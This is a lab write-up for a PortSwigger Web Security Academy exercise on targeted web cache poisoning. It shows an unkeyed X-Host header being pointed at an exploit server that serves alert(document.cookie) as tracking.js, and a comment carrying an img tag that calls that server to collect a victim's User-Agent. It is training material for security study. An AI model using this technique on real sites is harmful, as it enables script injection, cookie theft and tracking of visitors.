---
title: "Targeted Cache Poisoning via an Unknown Header | PortSwigger"
description: >-
  Targeted Cache Poisoning via an Unknown Header notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: face-woozy
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Targeted Cache Poisoning via an Unknown Header

### Targeted Web Cache Poisoning Using an Unknown Header

Poach the cache with a response that executes `alert(document.cookie)` in the browser of a visitor, **but only for a subset of users** corresponding to the victim.

#### Initial Observation

* The request/response is intercepted.

<figure><img src="../../.gitbook/assets/{796A221C-7A49-4DED-ABF1-B535279255B9}.png" alt=""><figcaption></figcaption></figure>

With the **Param Miner** extension, we start the detection of exploitable headers

<figure><img src="../../.gitbook/assets/{DCB734EE-B795-48BF-ABDD-93D7A1CD52E9}.png" alt=""><figcaption></figcaption></figure>

* The tool reveals a **header

<figure><img src="../../.gitbook/assets/{D8BCAADE-DDBE-48EE-A7EB-BA812DC6BD12}.png" alt=""><figcaption></figcaption></figure>

If `X-Host: test.com` is sent, the value is reinjected into the answer (in `src`).

```http
X-Host: test.com
```

#### Implementation of Payload

1. On the Exploit Server**, we create a resource **with the path/title**:
* `/resources/js/tracking.js`

<figure><img src="../../.gitbook/assets/{411AFDCB-B42C-4972-B068-D7461D9E1A1E}.png" alt=""><figcaption></figcaption></figure>

File Content:

```javascript
alert(document.cookie)
```

<figure><img src="../../.gitbook/assets/{FDD754D4-AA57-4933-8D7B-9D7635E6D4D4}.png" alt=""><figcaption></figcaption></figure>

#### Cache Poisoning Targeting X-Host

* The request is returned with:

```http
X-Host: exploit-0ae9007b03acd9a1802ccfa901070019.exploit-server.net
```

<figure><img src="../../.gitbook/assets/{A7E4C6DA-A199-42FA-8D14-48CA40B0F641}.png" alt=""><figcaption></figcaption></figure>

The page then loads the `tracking.js` from the exploit server, which triggers the alert.

<figure><img src="../../.gitbook/assets/{0B1758E4-1C9B-4776-AAF9-3FA9536B3E75}.png" alt=""><figcaption></figcaption></figure>

#### Targeting the Victim with the User Agent

* We note that the response varies according to `User-Agent` (via `Vary`), so to reach the victim we must **know the victim's User-Agent**.

<figure><img src="../../.gitbook/assets/{E82E8BD5-9468-4135-B5EA-408993403F6C}.png" alt=""><figcaption></figcaption></figure>

Post a comment that forces a request to the exploit server:

```http
<img src="https://exploit-0ae9007b03acd9a1802ccfa901070019.exploit-server.net/">
```

<figure><img src="../../.gitbook/assets/{5D53AD8C-ED0E-46C5-967F-2CB20D800A65}.png" alt=""><figcaption></figcaption></figure>

In the logs of the exploit server, the User Agent of the victim is recovered:

<figure><img src="../../.gitbook/assets/{B08A4A37-EF7A-4998-8BE6-B981F7FA5DE3}.png" alt=""><figcaption></figcaption></figure>

`Mozilla/5.0 (Victim) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36`
